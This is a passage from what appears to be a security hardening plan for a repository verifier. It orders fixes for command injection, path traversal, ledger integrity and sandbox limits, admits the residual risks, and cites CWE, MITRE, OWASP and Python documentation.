**Implement the controls in the order of evidence authority: stop command injection, then protect the ledger, then constrain the sandbox.** First remove every `shell=True` path and introduce `CommandId` plus a validated operand grammar. Second, implement trusted-root fd anchoring and reject symlinks, hard links, and traversal. Third, create a fully tested ledger with locks, atomic replacement, and claim binding. Fourth, introduce process groups, timeouts, resource limits, bounded output, and a dedicated unprivileged account. Fifth, add supply-chain verification and golden-contract tests. Only then perform large refactors while preserving the committed transcripts.

Residual risks remain. A low-privilege user can still exhaust its own quotas, tamper with files it owns, and communicate over permitted channels. Linux `RLIMIT_*` limits do not provide namespace isolation, seccomp filtering, or robust containment of privileged child processes. `flock` and `os.replace` do not prevent an administrator or another program from deleting the ledger directory. `O_NOFOLLOW` protects the final path component, not all intermediate names unless the entire walk is anchored by directory fds. These are reasons to run the verifier on disposable infrastructure, without access to production secrets, and to record a verdict as “evidence observed under named controls” rather than as an absolute proof of repository safety.

## 15. Authoritative source index

[1] https://cwe.mitre.org/data/definitions/78.html
> “The product constructs all or part of an OS command using externally-influenced input… but it does not neutralize or incorrectly neutralizes special elements.”

[2] https://mitre-explorer.org/cti/capec/CAPEC-88
> “Use language APIs rather than relying on passing data to the operating system shell or command line.”

[3] https://attack.mitre.org/techniques/T1677/
> “Adversaries may manipulate continuous integration / continuous development (CI/CD) processes by injecting malicious code into the build process.”

[4] https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html
> “The primary defense is to avoid calling OS commands directly. Built-in library functions are a very good alternative.”

[5] https://cwe.mitre.org/data/definitions/22.html
> “The product uses external input to construct a pathname… but does not properly neutralize special elements… [that] cause the pathname to resolve to a location outside of the restricted directory.”

[6] https://cwe.mitre.org/data/definitions/59.html
> “The product attempts to access a file based on the filename, but it does not properly prevent that filename from identifying a link… that resolves to an unintended resource.”

[7] https://cwe.mitre.org/data/definitions/367.html
> “The product checks the state of a resource before using that resource, but the resource's state can change between the check and the use.”

[8] https://docs.python.org/zh-cn/3.9//library/resource.html
> “resource.RLIMIT_CPU… RLIMIT_FSIZE… RLIMIT_NPROC… RLIMIT_AS.”

[9] https://docs.python.org/3.10/library/tempfile.html
> “Return a new directory safely created in a secure manner under the directory tmp_dir. This underlying algorithm… creates a directory with permissions 0o700 on Unix.”

[10] https://docs.python.org/zh-cn/3.12/library/shlex.html
> “There is a shlex.split() function that can be used… to parse command lines… Calling this function from within a shell can lead to security issues.”

[11] https://docs.python.org/3.10/library/os.html
> “os.replace(src, dst): Rename the file or directory src to dst, overwriting if dst exists… is required to be atomic on POSIX platforms.”

[12] https://attack.mitre.org/techniques/T1195/001/
> “Adversaries may manipulate software dependencies and development tools prior to receipt by a final consumer for the purpose of data or system compromise.”

[13] https://docs.python.org/3.10/library/fcntl.html
> “The fcntl.flock() interface on Linux… provide advisory file locking.”

[14] https://docs.python.org/3.10/library/shlex.html
> “The shlex class makes it easy to write lexical analyzers for simple syntaxes resembling that of the Unix shell.”

[15] https://martinfowler.com/distributedComputing/refactoring.pdf
> “With manual refactoring you need to have a battery of tests that exercise the code sufficiently to give you confidence that you won't introduce new bugs.”

[16] https://www.renrendaima.com/article/30078.html
> “open、fopen 默认会跟随软链接，先 stat 判断再 open 的写法在两步之间留有窗口，攻击者只要在这个窗口里换掉链接就能达成目的。”

[17] https://www.pact.io/
> “Contract testing at scale… Fast, easy and reliable testing for integrating web apps, APIs and microservices.”
